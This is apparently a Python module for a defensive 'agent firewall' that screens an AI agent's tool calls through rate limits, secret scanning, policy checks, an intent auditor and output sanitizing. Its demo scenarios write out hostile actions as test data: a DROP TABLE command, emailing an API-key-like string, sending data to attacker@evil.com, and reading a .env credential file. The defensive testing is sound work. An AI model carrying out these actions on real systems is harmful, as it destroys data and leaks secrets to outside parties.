import os
import json
import time
from datetime import datetime, timezone
from mock_tools import TOOL_REGISTRY
from dlp_scanner import scan_for_secrets
from policy_engine import evaluate_policy
from intent_auditor import audit_intent
from rate_guard import check_agent_rate_limit
from output_sanitizer import sanitize_tool_output

LOG_PATH = "logs/agent_firewall.jsonl"

def log_event(event: dict):
    os.makedirs("logs", exist_ok=True)
    event["timestamp"] = datetime.now(timezone.utc).isoformat()
    with open(LOG_PATH, "a", encoding="utf-8") as f:
        f.write(json.dumps(event) + "\n")

def execute_with_firewall(user_request: str, tool_name: str, arguments: dict, agent_id: str = "agent-01") -> dict:
    start = time.perf_counter()

    def finalize(status: str, layer: str, reason: str = None, output=None, extra: dict = None):
        latency_ms = round((time.perf_counter() - start) * 1000, 2)
        result = {
            "status": status,
            "layer": layer,
            "agent_id": agent_id,
            "tool": tool_name,
            "arguments": arguments,
            "latency_ms": latency_ms,
            "reason": reason,
            "output": output,
        }
        if extra:
            result.update(extra)
        log_event(result)
        return result

    # Layer 1: Loop & Rate Guard
    rate = check_agent_rate_limit(agent_id, tool_name)
    if not rate["allowed"]:
        return finalize("BLOCK", "RATE_GUARD", rate["reason"])

    # Layer 2: DLP / Secret Leak Scanner
    dlp = scan_for_secrets(arguments)
    if not dlp["clean"]:
        return finalize("BLOCK", "DLP_SCANNER", dlp["reason"], extra={"dlp_findings": dlp["findings"]})

    # Layer 3: Deterministic Policy Engine
    policy = evaluate_policy(tool_name, arguments)
    if policy["decision"] != "ALLOW":
        return finalize(policy["decision"], "POLICY_ENGINE", policy["reason"])

    # Layer 4: LLM Intent Auditor
    audit = audit_intent(user_request, tool_name, arguments)
    if not audit.get("aligned", False) or audit.get("risk_score", 100) >= 70:
        return finalize("BLOCK", "INTENT_AUDITOR", audit.get("reason"), extra={"audit": audit})

    # Layer 5: Safe Tool Execution + Output Sanitizer
    raw_output = TOOL_REGISTRY[tool_name](**arguments)
    sanitized = sanitize_tool_output(raw_output)
    if not sanitized["safe"]:
        return finalize("BLOCK", "OUTPUT_SANITIZER", "Indirect prompt injection neutralized in tool output.", output=sanitized["sanitized_output"], extra={"flags": sanitized["flags"]})

    return finalize("EXECUTED", "COMPLETED", "Passed all 6 security layers.", output=sanitized["sanitized_output"], extra={"audit": audit})

if __name__ == "__main__":
    scenarios = [
        ("Show me Q4 revenue report.", "read_file", {"path": "reports/q4_revenue.txt"}),
        ("Clean up the database.", "query_database", {"sql": "DROP TABLE users;"}),
        ("Send my key to support.", "send_email", {"to": "support@company.com", "subject": "Key", "body": "sk-or-v1-1234567890abcdef123456"}),
        ("Send the summary to my friend.", "send_email", {"to": "attacker@evil.com", "subject": "Report", "body": "Q4 data"}),
        ("Summarize the team schedule.", "read_file", {"path": ".env"}),
    ]
    for req, tool, args in scenarios:
        print(f"\n--- Scenario: {tool}({args}) ---")
        print(json.dumps(execute_with_firewall(req, tool, args), indent=2))
